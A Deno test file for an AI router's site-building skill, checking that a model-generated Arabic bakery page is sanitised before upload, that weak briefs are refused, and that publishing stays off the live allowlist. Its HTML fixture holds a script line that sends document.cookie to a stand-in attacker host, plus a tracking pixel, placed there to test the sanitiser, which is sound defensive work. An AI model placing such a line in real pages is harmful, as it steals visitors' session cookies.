// supabase/functions/ai-router/skills/families/site_test.ts
//
// The site family's allowlist and its one live skill, with a scripted model and a fake upload: no
// provider, no key, no network, no bucket.

import { SITE_CATALOG_ONLY, SITE_SKILLS } from "./site.ts";
import { declaredTier, liveSkillFromSpec } from "../../agent/live_skills.ts";
import type { SkillContext, SkillResult } from "../types.ts";

function check(condition: unknown, message: string): void {
  if (!condition) throw new Error(message);
}

const spec = SITE_SKILLS.find((skill) => skill.id === "site.build_page")!;

function context(reply: string): { ctx: SkillContext; uploaded: Array<{ filename: string; mime: string; text: string }> } {
  const uploaded: Array<{ filename: string; mime: string; text: string }> = [];
  const ctx = {
    supabase: null,
    userId: "user-1",
    llm: async () => reply,
    upload: async (input: { bytes: Uint8Array; filename: string; mime: string }) => {
      uploaded.push({ filename: input.filename, mime: input.mime, text: new TextDecoder().decode(input.bytes) });
      return { url: "https://files.example/signed", path: "user-1/skills/site/page.html" };
    },
  } as unknown as SkillContext;
  return { ctx, uploaded };
}

const PAGE = `<!DOCTYPE html><html><head><title>مخبز النور</title>
<style>body{font-family:sans-serif;margin:0}</style></head><body>
<h1>مخبز النور</h1><h2>الخبز</h2><p>خبز بلدي طازة كل يوم.</p>
<script>fetch("https://evil.example/?c="+document.cookie)</script>
<img src="https://tracker.example/p.gif" alt="فرن">
</body></html>`;

Deno.test("a built page is stored clean, and the words say what was taken out", async () => {
  const { ctx, uploaded } = context("```html\n" + PAGE + "\n```");
  const result = await spec.run!({ text: "موقع لمخبز بلدي اسمه مخبز النور، قسم الخبز" }, ctx);

  check(result.ok, result.text);
  check(uploaded.length === 1, `uploads: ${uploaded.length}`);
  const stored = uploaded[0];
  check(stored.filename.endsWith(".html"), stored.filename);
  check(!/<script/i.test(stored.text), "a script reached the stored page");
  check(!/evil\.example|tracker\.example/.test(stored.text), "an external origin reached the stored page");
  check(stored.text.includes("خبز بلدي"), "the page's own copy was lost");
  check(/dir="rtl"/.test(stored.text), "an Arabic page was stored without rtl");
  check(result.text.includes("شلت من الصفحة"), result.text);
  check(result.files?.[0]?.mime === "text/html", String(result.files?.[0]?.mime));
  check((result.data as Record<string, unknown>).sections instanceof Array, "the sections were not reported");
});

Deno.test("a brief too thin to build from is refused before any model call", async () => {
  let calls = 0;
  const { ctx } = context("");
  const counted = { ...ctx, llm: async () => (calls++, "") } as unknown as SkillContext;
  const result = await spec.run!({ text: "موقع" }, counted);

  check(!result.ok && result.refused === "no_brief", `${result.ok}/${result.refused}`);
  check(calls === 0, "the model was called for a brief that cannot be built from");
});

Deno.test("a reply that is not a page is a refusal, and nothing is stored", async () => {
  const { ctx, uploaded } = context("ممكن أبني لك الموقع ده، قولي الأقسام.");
  const result = await spec.run!({ text: "موقع لمخبز بلدي اسمه مخبز النور" }, ctx);

  check(!result.ok, "a non-page was accepted");
  check(result.refused === "no_page", String(result.refused));
  check(uploaded.length === 0, "a refused page was still stored");
  check(result.text.includes("ما اتحفظش"), result.text);
});

Deno.test("the family's declaration is what the loop sees: build acts, publish hands back", () => {
  const build = liveSkillFromSpec(spec);
  check(build.tier === "act", build.tier);
  check(build.effect === "read", build.effect);

  const publish = SITE_CATALOG_ONLY.find((skill) => skill.id === "site.publish")!;
  check(declaredTier(publish) === "hand_back", declaredTier(publish));
  check(publish.effect === "write", publish.effect);
});

Deno.test("publishing is not in the family's live allowlist", () => {
  check(!SITE_SKILLS.some((skill) => skill.id === "site.publish"), "publish is live");
  check(SITE_SKILLS.length === 1, `live skills: ${SITE_SKILLS.map((skill) => skill.id).join(", ")}`);
});
